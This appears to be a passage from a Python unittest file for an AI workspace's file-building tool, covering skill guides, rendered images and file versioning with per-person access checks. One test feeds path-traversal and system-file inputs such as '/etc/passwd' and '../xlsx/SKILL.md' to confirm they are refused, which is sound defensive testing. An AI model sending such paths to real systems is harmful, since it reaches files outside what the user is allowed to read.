        code = "print(f'{{braces}} {x}')"
        tool.call({"code": code, ask_refs.SESSION_RESULTS: ["forged"]}, events())
        self.assertEqual(got[0]["code"], code)               # never printed as references
        self.assertEqual(got[0][ask_refs.SESSION_RESULTS], events())   # the host's, not given


class PagePackages(unittest.TestCase):
    def test_the_bundled_stack_is_said_only_where_the_shell_has_the_toolchain(self):
        # a capability said as it is on this host (``file_build.spec``): never where the
        # sandbox cannot be made or no valid toolchain is bound, and never a style
        from unittest import mock
        from operating import ask_shell
        from operator_api import file_build
        bound = (("/s", ("store/v10/projects",)), "")
        for shell, web, said in (((True, ""), bound, True), ((False, "no bwrap"), bound, False),
                                 ((True, ""), (None, "none installed"), False)):
            with mock.patch.object(ask_shell, "available", return_value=shell), \
                    mock.patch.object(ask_shell, "web_toolchain", return_value=web):
                text = file_build.spec()["description"]
            self.assertEqual(file_build.PAGE_PACKAGES in text, said)
            self.assertEqual(file_build.PAGE_NO_PACKAGES in text, not said)
            self.assertIn(file_build.PAGE_LINE, text)


class ClaudesWayOffered(unittest.TestCase):
    """Claude's way of making a file is offered, never enforced (owner 12-08: the model decides,
    no step is forced): the tool says to read the skill for the kind of file, to look at every
    page as the person will before handing it over, to carry a judgment call into the file and
    the company's logo on what goes out in its name; a file is kept whether or not the session
    read a skill or looked."""

    def test_the_way_is_said_and_nothing_is_held_back_for_it(self):
        import os
        import tempfile
        from unittest import mock
        from operating import ask_shell
        from operator_api import file_build
        said = file_build.SPEC["description"]
        self.assertIn(file_build.KEEP_LINE, said)
        for words in ("plx.skill", "look at what you made", "judgment call", "company-logo"):
            self.assertIn(words, file_build.KEEP_LINE)
        self.assertIn("plx-look", ask_shell.DESCRIPTION)
        for gone in ("design_first", "skill_first", "look_first", "READ_FIRST"):
            self.assertFalse(hasattr(file_build, gone), gone)
        # kept with no skill read and nothing looked at: the session's own choice
        folder = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, folder, True)
        files = []
        for name, data in (("n.csv", b"a,b\n1,2\n"), ("memo.docx", b"PK not really")):
            path = os.path.join(folder, name)
            with open(path, "wb") as fh:
                fh.write(data)
            files.append({"name": name, "path": path})
        host = Host()
        with mock.patch.object(file_build, "_private_file", return_value=""):
            got = file_build.give(host, Reader(), {"files": files}, events())
        self.assertEqual([k["name"] for k in got["kept"]], ["n.csv", "memo.docx"], got)
        self.assertNotIn("not_kept", got)

    def test_a_csv_is_drawn_as_a_sheet_when_looked_at(self):
        # the workspace's plx-look draws a CSV as a sheet; plx.build_file and plx.look the same
        from operator_api import file_build
        self.assertIn("csv", file_build.SHEETS)
        self.assertIn("csv", file_build.OFFICE)


class Guides(unittest.TestCase):
    def test_each_skill_answers_its_own_files_and_nothing_outside_it(self):
        # Anthropic's public skills, read on demand as Claude reads them: each offered skill
        # answers its SKILL.md and files inside it; another skill, a path out of the skill
        # or a missing file is refused, never answered with another file
        from operator_api import file_build
        names = file_build.GUIDE_SPEC["inputSchema"]["properties"]["skill"]["enum"]
        self.assertTrue({"xlsx", "docx", "pptx", "pdf", "frontend-design"} <= set(names))
        for name in names:
            got = file_build.guide({"skill": name})
            self.assertEqual((got["skill"], got["file"]), (name, "SKILL.md"))
            self.assertIn(f"name: {name}", got["text"])
        self.assertIn("text", file_build.guide({"skill": "pdf", "file": "REFERENCE.md"}))
        for bad in ({"skill": "zip"}, {"skill": ["xlsx"]}, {},
                    {"skill": "pdf", "file": "../xlsx/SKILL.md"},
                    {"skill": "pdf", "file": "/etc/passwd"}, {"skill": "pdf", "file": "nope.md"}):
            got = file_build.guide(bad)
            self.assertIn("refused", got, bad)
            self.assertNotIn("text", got, bad)


class Images(unittest.TestCase):
    def test_every_rendered_page_reaches_the_model(self):
        from operating.agent_session import _local_content
        png = base64.b64encode(b"\x89PNG\r\n\x1a\n0000").decode()
        block = {"type": "image", "data": png, "mimeType": "image/png"}
        got = _local_content({"outputs": [], "_image_blocks": [block, block]})
        self.assertEqual([b["type"] for b in got], ["text", "image", "image"])
        self.assertNotIn(png, got[0]["text"])


if __name__ == "__main__":
    unittest.main()


class FileVersions(unittest.TestCase):
    """A file fixed or edited again is that file's next version, never a second file
    (12-15: a page saved with a script error, rebuilt under another name, and "ignore the
    other file"): the workspace gives it naming the file it replaces, only one the person
    may open; it fetches any file the person may read through the same door; and a turn is
    told the files its chat made, each once at its latest version."""

    def _private(self, name, data):
        import os
        import tempfile
        folder = tempfile.mkdtemp()   # 0700, this user's: what the session host reads out
        self.addCleanup(shutil.rmtree, folder, True)
        path = os.path.join(folder, name)
        with open(path, "wb") as fh:
            fh.write(data)
        return path

    def test_a_given_file_names_the_file_it_replaces_and_the_answer_shows_it_once(self):
        from unittest import mock
        from operator_api import assistant_tools, doc_layout, file_build
        host, opened = Host(), []

        def door(backend, reader, handle, text=True):
            opened.append((reader.key, handle))
            if handle != "file:f_" + "1".zfill(24):
                raise doc_layout.Unopened({"error": {"code": "not_found", "message": "not one of yours"}})
            return "dash.csv", b"a\n"
        with mock.patch.object(doc_layout, "_opened", door):
            first = file_build.give(host, Reader(), {"files": [
                {"name": "dash.csv", "path": self._private("dash.csv", b"a,b\n1,2\n")}]})
            again = file_build.give(host, Reader(), {"files": [
                {"name": "dashboard_fixed.csv", "path": self._private("x.csv", b"a,b\n1,3\n"),
                 "version_of": first["kept"][0]["download_url"].replace(
                     "/api/instruct/files/", "file:")}]})
            # a file the person may not open, or no file of the Ask's: refused, nothing kept
            for older in ("file:f_" + "9".zfill(24), "sharepoint://x/y.csv", "file:../f_1"):
                before = len(host.up.kept)
                got = file_build.give(host, Reader(), {"files": [
                    {"name": "z.csv", "path": self._private("z.csv", b"z\n"),
                     "version_of": older}]})
                self.assertEqual((got["kept"], len(host.up.kept)), ([], before), got)
                self.assertIn("z.csv", got["not_kept"])
        self.assertEqual(again["kept"][0]["version_of"], "file:f_" + "1".zfill(24))
        self.assertIn(("ana", "file:f_" + "9".zfill(24)), opened)   # as the person
        made = assistant_tools.documents([
            {"type": "tool_call", "name": "plx.shell", "result": json.dumps(r)}
            for r in (first, again)])
        self.assertEqual([(d["name"], [v["download_url"] for v in d.get("versions", [])])
                          for d in made],
                         [("dashboard_fixed.csv", [first["kept"][0]["download_url"]])])
        # a version of a file an earlier turn made: that file is its earlier version
        later = assistant_tools.documents([
            {"type": "tool_call", "name": "plx.shell", "result": json.dumps(again)}])
        self.assertEqual(later[0]["versions"], [{"download_url": first["kept"][0][
            "download_url"]}])

    def test_a_new_version_of_an_earlier_turns_file_keeps_its_whole_chain(self):
        # 12-15 walk: turn 1 built a page twice (v1, v2); turn 2 edited v2 from the shell and
        # the switcher showed only v2 and the edit, v1 gone from the answer
        from operator_api import assistant_tools, file_build
        f = lambda n: "/api/instruct/files/f_" + str(n).zfill(24)   # noqa: E731
        seen = []

        class Backend:
            def _sp_chat_details(self, reader, artifact_id):
                seen.append((reader.key, artifact_id))
                return [{"documents": [
                    {"name": "rev.html", "kind": "html", "size": 5,
                     "download_url": f(2), "artifact_url": f(2) + "/artifact.html",
                     "versions": [{"download_url": f(1), "name": "rev.html", "size": 4,
                                   "artifact_url": f(1) + "/artifact.html"}]},
                    {"name": "junk", "download_url": "https://elsewhere/x"},
                    "not a document"]}]
        chains = file_build.chat_versions(Backend(), Reader(), "c1")
        self.assertEqual(seen, [("ana", "chat:c1")])   # the person's own chat, nothing else
        self.assertEqual(list(chains), [f(2)])
        edit = {"kept": [{"name": "rev.html", "kind": "html", "size": 6, "download_url": f(3),
                          "artifact_url": f(3) + "/artifact.html",
                          "version_of": "file:f_" + "2".zfill(24)}]}
        events = [{"type": "tool_call", "name": "plx.shell", "result": json.dumps(edit)}]
        made = assistant_tools.documents(events, chains)
        self.assertEqual([(d["download_url"], [v["download_url"] for v in d["versions"]])
                          for d in made], [(f(3), [f(1), f(2)])])
        self.assertEqual(made[0]["versions"][0]["artifact_url"], f(1) + "/artifact.html")
        # a file no answer of this chat showed: known by itself only, never guessed
        self.assertEqual([v["download_url"] for v in assistant_tools.documents(
            events, {})[0]["versions"]], [f(2)])
        # what the answer carries is a valid answer document
        from operator_api import models as m
        m.AskDocument(**made[0])
        self.assertEqual(file_build.chat_versions(object(), Reader(), "c1"), {})

    def test_the_workspace_fetches_a_file_through_the_persons_door_whole(self):
        from unittest import mock
        from operator_api import doc_layout, file_build

        def door(backend, reader, handle, text=True):
            if reader.key != "ana" or handle != "file:f_a":
                raise doc_layout.Unopened({"error": {"code": "not_found", "message": "not one of yours"}})
            return "page.html", data
        for n in (1, 10, 60):   # pieces: none lost, none doubled
            data = bytes(range(256)) * n
            got, offset = b"", 0
            with mock.patch.object(doc_layout, "_opened", door), \
                    mock.patch.object(file_build, "FETCH_PIECE", 1000):
                while True:
                    piece = file_build.fetch(Host(), Reader(), {"file": "file:f_a",
                                                                "offset": offset})
                    got += base64.b64decode(piece["data"])
                    offset += len(base64.b64decode(piece["data"]))
                    if piece["eof"]:
                        break
                refused = file_build.fetch(Host(), Reader(), {"file": "file:f_b"})
                unknown = file_build.fetch(Host(), Reader(), {"file": "file:f_a", "path": "/"})
            self.assertEqual((got, piece["name"], piece["size"]), (data, "page.html", len(data)))
            self.assertIn("not one of yours", refused["refused"])
            self.assertIn("unknown argument", unknown["refused"])

    def test_a_turn_is_told_its_chats_files_at_their_latest_version(self):
        from operator_api import file_build
        f = lambda n: "/api/instruct/files/f_" + str(n).zfill(24)   # noqa: E731
        seen = []

        class Backend:
            def _sp_chat_details(self, reader, artifact_id):
                seen.append((reader.key, artifact_id))
                return [   # newest first, as the work log reads them
                    {"documents": [{"name": "Growth.html", "kind": "html", "size": 9,
                                    "download_url": f(3), "versions": [{"download_url": f(1)}]}]},
                    {"documents": []},
                    {"documents": [{"name": "growth.html", "kind": "html", "size": 8,
                                    "download_url": f(1)},
                                   {"name": "rows.csv", "kind": "csv", "size": 2,
                                    "download_url": f(2)}]}]
        files = file_build.chat_files(Backend(), Reader(), "c1")
        self.assertEqual(seen, [("ana", "chat:c1")])
        self.assertEqual([(x["name"], x["file"]) for x in files],
                         [("rows.csv", "file:f_" + "2".zfill(24)),
                          ("Growth.html", "file:f_" + "3".zfill(24))])
        line = file_build.chat_files_line(files)[0]
        self.assertIn("Growth.html (file:f_" + "3".zfill(24) + ")", line)
        self.assertNotIn("f_" + "1".zfill(24), line)
        self.assertEqual(file_build.chat_files(object(), Reader(), "c1"), [])

